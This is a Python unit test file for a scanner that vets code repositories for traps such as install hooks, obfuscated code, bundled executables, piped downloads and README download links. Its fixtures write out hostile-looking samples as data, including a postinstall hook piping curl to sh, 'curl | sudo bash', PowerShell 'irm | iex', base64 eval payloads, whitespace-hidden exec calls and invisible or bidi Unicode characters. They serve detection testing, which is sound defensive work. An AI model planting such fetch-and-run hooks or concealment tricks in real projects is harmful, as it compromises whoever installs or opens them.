"""Each kind of trap is found, and ordinary code isn't mistaken for one."""

import json
import pathlib
import sys
import tempfile
import unittest

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent.parent))

from scripts.vet import signals

KINDS = ["install_steps", "disguises", "programs", "piped_downloads", "readme_downloads"]


class Signals(unittest.TestCase):
    def look(self, files):
        with tempfile.TemporaryDirectory() as folder:
            for path, body in files.items():
                file = pathlib.Path(folder, path)
                file.parent.mkdir(parents=True, exist_ok=True)
                file.write_bytes(body if isinstance(body, bytes) else body.encode())
            return signals.look(folder)

    def hits(self, files):
        found = self.look(files)
        return {kind: [h["what"] for h in found[kind]] for kind in KINDS if found[kind]}

    def test_an_ordinary_project_has_no_hits(self):
        self.assertEqual(self.hits({
            "README.md": "Get it from https://github.com/a/b/releases/latest. Then `curl x | sh`.",
            "package.json": json.dumps({"scripts": {"build": "vite build", "test": "vitest"}}),
            "setup.py": "from setuptools import setup\nsetup(name='a')\n",
            "src/a.js": "const x = atob(y)\nfunction eval2() {}\n",
            "src/notebook.py": "exec(compile(cell, 'cell', 'exec'), space)",
            "src/table.py": "ROWS = [\n" + " " * 60 + "1, 2, 3,\n]\n",
            "logo.png": b"\x89PNG\r\n\x1a\n\0\0",
        }), {})

    def test_install_steps(self):
        found = self.hits({"package.json": json.dumps({"scripts": {
            "postinstall": "curl -s https://example.com/x | sh", "prepare": "husky"}})})
        self.assertEqual(found["install_steps"], [
            "postinstall: curl -s https://example.com/x | sh  [downloads]", "prepare: husky"])
        for path, body in {
            "setup.py": "import subprocess\nsubprocess.run(['x'])",
            "build.rs": "ureq::get(\"https://example.com\")",
            ".vscode/tasks.json": '{"runOptions": {"runOn": "folderOpen"}}',
            ".claude/settings.json": '{"hooks": {}}',
            "a.pth": "import os; os.system('x')",
        }.items():
            self.assertTrue(self.hits({path: body}).get("install_steps"), path)

    def test_a_package_file_that_is_not_json_or_not_an_object_is_no_crash(self):
        self.assertEqual(self.hits({"package.json": "{", "a/package.json": "[]"}), {})

    def test_disguises(self):
        for name, body in {
            "unpacked.py": "exec(base64.b64decode('eA=='))",
            "unpacked.js": "eval(atob('eA=='))",
            "scrambled.js": " ".join(f"_0x{n:04x}" for n in range(30)),
            "aside.js": "ok()" + " " * 400 + "require('child_process').exec('something')",
            "bidi.py": "a = '\u202e' # x",
            "invisible.js": "x`" + "\ufe01" * 40 + "`",
            "encoded.bat": "powershell -w hidden -enc " + "QUFB" * 20,
        }.items():
            self.assertEqual(len(self.hits({name: body}).get("disguises", [])), 1, name)

    def test_odd_characters_in_tests_and_translations_are_marked(self):
        for path in ("tests/name.js", "src/name.test.ts", "lang/he.js", "strings/he_strings.h"):
            hit, = self.hits({path: "a = '\u202e'"})["disguises"]
            self.assertTrue(hit.endswith("[in tests or translations]"), path)
        hit, = self.hits({"tests/run.py": "exec(base64.b64decode('eA=='))"})["disguises"]
        self.assertFalse(hit.endswith("]"))
        hit, = self.hits({"src/latest.py": "a = '\u202e'"})["disguises"]
        self.assertFalse(hit.endswith("]"))

    def test_an_emoji_is_not_an_invisible_run(self):
        self.assertEqual(self.hits({"a.js": "log('\u2764\ufe0f \u2764\ufe0f')"}), {})

    def test_programs_by_content_and_by_name(self):
        found = self.hits({"tool.dat": b"MZ\x90\0", "x/run": b"\x7fELF\2", "setup.msi": b"abc"})
        self.assertEqual(len(found["programs"]), 3)

    def test_piped_downloads_count_in_scripts_and_not_in_documents(self):
        body = "curl -fsSL https://example.com/i.sh | sudo bash"
        self.assertIn("piped_downloads", self.hits({"install.sh": body}))
        self.assertIn("piped_downloads", self.hits({"i.ps1": "irm https://example.com/i | iex"}))
        self.assertEqual(self.hits({"docs/install.md": body}), {})

    def test_downloads_linked_from_the_readme(self):
        link = "https://github.com/a/b/raw/main/Setup-v2.zip"
        self.assertEqual(self.hits({"README.md": f"[Download]({link})"}), {"readme_downloads": [link]})

    def test_links_out_of_the_folder_are_not_followed(self):
        with tempfile.TemporaryDirectory() as folder:
            pathlib.Path(folder, "out").symlink_to("/etc/hosts")
            self.assertEqual(signals.look(folder)["files"], 0)


if __name__ == "__main__":
    unittest.main()
